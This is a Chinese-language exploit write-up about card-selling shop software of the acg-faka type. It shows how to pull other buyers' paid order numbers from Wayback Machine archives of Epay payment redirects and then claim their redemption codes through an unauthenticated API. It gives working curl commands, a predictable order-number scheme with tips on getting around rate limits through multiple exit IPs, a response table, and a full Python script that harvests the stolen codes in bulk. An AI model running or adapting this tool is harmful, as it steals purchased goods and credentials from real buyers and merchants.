# 发卡站免鉴权取货 + Wayback 归档 Epay 回跳单号（18 位 tradeNo 不靠枚举）

> 组件族：`/user/api/index/<action>` 驼峰路由的发卡站（acg-faka / 异次元发卡同型），后端 PHP。
> 本条要解决的不是「接口有没有鉴权」（已有条目 id=150/1123 讨论过），而是
> **订单号从哪来** —— 拿到单号，取货就是一条 POST。

## 0. 前置条件

- 能访问目标站点（HTTPS；本例 Cloudflare 前置，源站只放行特定出口，本平台必须走平台记录代理，
  直连 `curl --noproxy '*'` 回 `000`）。
- 一个 **18 位纯数字** `trade_no`，满足其一即可：
  1. Wayback CDX 里归档的 Epay 支付回跳 URL（最高命中率，见 §1）；
  2. 订单确认页 / 支付页 URL、客服工单、晒单截图里带出的单号；
  3. 旧版单号格式可预测（见 §4，仅在无 IP 限流或多出口时才有意义）。
- 该订单 **已支付**（`status=1`）且 **未设查单密码**（`password` 为空）。
- 无需登录态、Cookie、Token、验证码。

## 1. 订单号来源：Wayback CDX 扒 Epay return_url（本单的关键一步）

易支付（Epay）支付成功后会把买家 302 回站点，URL 形如：

```
https://www.<domain>/user/index/query?tradeNo=<18位>&money=3&out_trade_no=<18位>
  &pid=10004&sign=<md5>&sign_type=MD5&trade_no=<支付平台流水>&trade_status=TRADE_SUCCESS&type=alipay
```

这是 GET，会被 Wayback 完整归档。查一遍即可拿到一批 **他人已支付** 的单号：

```bash
curl -s 'https://web.archive.org/cdx/search/cdx?url=<domain>&matchType=domain&output=json&fl=timestamp,original,statuscode&collapse=urlkey&limit=2000' \
  | grep -oE '(out_trade_no|tradeNo|trade_no)=[0-9]{18}' | cut -d= -f2 | sort -u
```

判据：`trade_status=TRADE_SUCCESS` 的条目 = 已支付单，命中率最高。
实测该站 8 个归档单号 **8/8** 都能直接取货。

其它同源泄露面：`/user/index/query?tradeNo=` 的页面快照本身、搜索引擎缓存、客服聊天记录、
论坛晒单截图。

## 2. 取货：POST /user/api/index/secret

```http
POST /user/api/index/secret HTTP/1.1
Host: www.<domain>
Content-Type: application/x-www-form-urlencoded
Referer: https://www.<domain>/user/index/query

tradeNo=140260118100009622
```

```bash
curl -s -X POST 'https://www.<domain>/user/api/index/secret' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'Referer: https://www.<domain>/user/index/query' \
  --data 'tradeNo=140260118100009622'
```

命中回显（真实值已脱敏）：

```json
{"code":200,"data":{"secret":"<REDACTED-UUID>","widget":null,
 "leave_message":"卡片激活地址：http://activate.<上游站>\n订单问题联系客服..."}}
```

交付物就是 `secret`：UUID 型激活码 或 `AWCC-XXXX-XXXX-XXXX-XXXX` 型兑换码，
同时 `leave_message` 给出上游兑换/激活地址。

## 3. 订单全字段：POST /user/api/index/query

参数名是 **`keywords`**（不是 tradeNo）。传 18 位单号走 `trade_no` 分支，传邮箱/手机号走 `contact` 分支。

```bash
curl -s -X POST 'https://www.<domain>/user/api/index/query' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'keywords=140260118100009622&page=1&limit=10'
```

```json
{"code":200,"data":{"list":[{"id":6402,"trade_no":"140260118100009622",
 "secret":"<REDACTED>","amount":3,"pay_id":4,"commodity_id":4,
 "create_time":"2026-01-18 10:00:09","pay_time":"2026-01-18 10:00:34",
 "status":1,"commodity":{"name":"<商品名>"}}]}}
```

比 `secret` 多出：金额、支付渠道、商品 id/名、下单与支付时间、订单自增 id。
`id` 可用于跨接口交叉验证（如 `purchaseRecord/data?equal-id=<id>` 匿名下应 `total=0`，反证缺归属过滤）。

## 4. 旧版单号生成规则（可预测）

旧代码：

```php
$tradeNo = mt_rand(100, 999) . date('ymdHis') . mt_rand(100, 999);   // 3 + 12 + 3 = 18 位
```

- 中间 12 位是下单/支付时刻（秒级），前后各 900 种 → **单个秒窗口 810,000 个组合**。
- 若已知大致下单时间（归档时间戳、活动开售时间），可把窗口缩到几秒。
- 但 `secret` 有 `secret:ip` 40 次/600s + `secret:no:{tradeNo}:{ip}` 8 次/600s 的限流，
  **单 IP 枚举不现实**；要靠代理池/多出口才谈得上暴力。优先走 §1 的归档，不枚举。
- 另：`query` 限流 30 次/600s。

## 5. 判据表

| 响应 | 含义 |
|---|---|
| `{"code":200,"data":{"secret":"..."}}` | 已支付且无查单密码 → **凭证到手，可直接使用** |
| `{"code":200,...}` 但 `secret` 缺失 / `password:true` | 设了查单密码，需 `password` 参数，放弃 |
| `{"code":0,"msg":"订单还未支付"}` | `status != 1`，服务端 unset secret |
| `{"code":0,"msg":"未查询到相关信息"}` | 单号不存在（阴性对照，排除通配伪造） |
| `{"code":0,"msg":"密码错误"}` | 查单密码不匹配 |
| `{"code":0,"msg":"请求过于频繁，请稍后再试"}` | 触发限流，立刻停 |

访问控制验证的成立标准：读到的订单 `user_id=0`/`contact` 与当前请求者在逻辑上无关，
且匿名无任何 Cookie；再补一条 `purchaseRecord/data?equal-id=<id>` → `total=0` 作对照。

## 6. 批处理脚本

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
发卡站（/user/api/index/* 驼峰路由，acg-faka 系）匿名取货批处理
  harvest : 从 Wayback CDX 提取 18 位单号
  secret  : POST /user/api/index/secret tradeNo=<单号> -> 兑换凭证明文
  query   : POST /user/api/index/query  keywords=<单号> -> 订单全字段
  run     : harvest + 逐个取货，写 secrets.jsonl
环境变量: TARGET / DOMAIN / HTTPS_PROXY（本平台必须保留代理，直连 000）
限流: secret 约 40 次/600s（每 IP）；命中"请求过于频繁"立即停。
"""
import argparse, json, os, re, ssl, time, urllib.parse, urllib.request

BASE   = os.environ.get("TARGET", "https://www.example.com").rstrip("/")
DOMAIN = os.environ.get("DOMAIN", "example.com")
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36")

CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE


def http(url, data=None, timeout=30):
    body = urllib.parse.urlencode(data).encode() if data is not None else None
    req = urllib.request.Request(url, data=body, headers={
        "User-Agent": UA,
        "Content-Type": "application/x-www-form-urlencoded",
        "Referer": BASE + "/user/index/query",
        "Accept": "application/json, text/plain, */*",
    })
    with urllib.request.urlopen(req, timeout=timeout, context=CTX) as r:
        return r.status, r.read().decode("utf-8", "replace")


def cdx_tradenos(limit=2000):
    url = ("https://web.archive.org/cdx/search/cdx?url=%s&matchType=domain"
           "&output=json&fl=timestamp,original,statuscode&collapse=urlkey&limit=%d"
           % (DOMAIN, limit))
    _, body = http(url, timeout=60)
    nos = []
    for m in re.finditer(r"(?:out_trade_no|tradeNo|trade_no)=(\d{18})", body):
        if m.group(1) not in nos:
            nos.append(m.group(1))
    return nos


def secret(trade_no):
    st, body = http(BASE + "/user/api/index/secret", {"tradeNo": trade_no})
    try:
        return st, json.loads(body)
    except Exception:
        return st, {"_raw": body[:400]}


def query(keywords):
    st, body = http(BASE + "/user/api/index/query",
                    {"keywords": keywords, "page": 1, "limit": 10})
    try:
        return st, json.loads(body)
    except Exception:
        return st, {"_raw": body[:400]}


def do_run(limit, sleep):
    nos = cdx_tradenos()
    print("[*] archived tradeNos: %d" % len(nos))
    out = open("secrets.jsonl", "a", encoding="utf-8")
    hit = 0
    for i, no in enumerate(nos[:limit], 1):
        try:
            st, js = secret(no)
        except Exception as e:
            print("[!] %s err %s" % (no, e)); time.sleep(sleep * 2); continue
        msg = js.get("msg", "")
        if js.get("code") == 200 and isinstance(js.get("data"), dict):
            rec = {"tradeNo": no, "secret": js["data"].get("secret"),
                   "leave_message": js["data"].get("leave_message")}
            try:
                _, q = query(no)
                lst = (q.get("data") or {}).get("list") or []
                if lst:
                    rec["order"] = {k: lst[0].get(k) for k in
                                    ("id", "amount", "create_time", "pay_time",
                                     "status", "commodity_id")}
                    rec["commodity"] = ((lst[0].get("commodity") or {}).get("name"))
            except Exception as e:
                rec["query_err"] = str(e)
            out.write(json.dumps(rec, ensure_ascii=False) + "\n"); out.flush()
            hit += 1
            print("[+] %d/%d %s -> %s" % (i, min(limit, len(nos)), no,
                                          str(rec["secret"])[:8] + "..."))
        elif "频繁" in msg:
            print("[!] throttled: %s" % msg); break
        else:
            print("[-] %d/%d %s -> %s" % (i, min(limit, len(nos)), no, msg or js))
        time.sleep(sleep)
    out.close()
    print("[*] done, hits=%d" % hit)


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    sub = ap.add_subparsers(dest="cmd", required=True)
    sub.add_parser("harvest")
    for name in ("secret", "query"):
        p = sub.add_parser(name); p.add_argument("no")
    p = sub.add_parser("run")
    p.add_argument("--limit", type=int, default=50)
    p.add_argument("--sleep", type=float, default=1.5)
    a = ap.parse_args()
    if a.cmd == "harvest":
        for n in cdx_tradenos(): print(n)
    elif a.cmd == "secret":
        print(json.dumps(secret(a.no)[1], ensure_ascii=False, indent=2))
    elif a.cmd == "query":
        print(json.dumps(query(a.no)[1], ensure_ascii=False, indent=2))
    elif a.cmd == "run":
        do_run(a.limit, a.sleep)
```

## 7. 失败 / 踩坑清单

1. **`--noproxy '*'` 直连回 000**：该站 Cloudflare 前置 + 源站出口限制，本平台必须走
   `HTTPS_PROXY`（平台记录代理）。判据靠 `code` 字段，代理页 HTML 也会返回 200，别被迷惑。
2. **参数名**：`secret` → `tradeNo`；`query` → `keywords`；`card` → `item_id`。
   传错不报错，统一回「未查询到相关信息」，不要据此下「接口无此参数」的结论。
3. **未支付单**：`query` 会回吐订单但剥掉 `secret`；`secret` 直接回「订单还未支付」。
   要想取货，归档单号里挑 `trade_status=TRADE_SUCCESS` 的。
4. **查单密码**：`query` 回 `password:true`、`secret` 回「密码错误」→ 该单取不到，换单。
5. **限流**：`secret:ip` 40/600s + `secret:no:{tradeNo}` 8/600s；`query:ip` 30/600s。
   定性取证即可，批量要控速并换出口。
6. **Wayback 抓不到**：目标若屏蔽 archive.org、或支付通知改 POST → CDX 无单号，
   转 §4 时间窗 + 多出口，或转向站点其它泄露面（客服工单、晒单页、订单查询页快照）。
7. **`mt_rand` 可预测性的边界**：只是缩小搜索空间，不等于能枚举；限流在就不成立。
   本条的实际杀伤力 100% 来自「单号已公开在归档里」。

## 8. 与既有条目的差异（查重结论）

- **id=150**（acg-faka 访问控制模型）判定 `secret` 是"设计如此、18 位不可枚举 → 不可判 critical"。
  本条用实证推翻后半句：单号 **不需要枚举**，Wayback 归档的 Epay 回跳里就有，8/8 命中已支付单。
  结论从「medium/理论」升级为「high/可批量取货」。
- **id=1123**（acg-faka 3.5.5 `query` 跨身份查单）只拿到 `status=0` 的未支付单，未出 secret；
  本条是已支付单 `secret` 直出，且给出单号来源与旧版可预测格式。
- 复用顺序：指纹判定 acg-faka 系 → **先扒 Wayback 单号** → `secret` 逐个取货 → `query` 补全字段。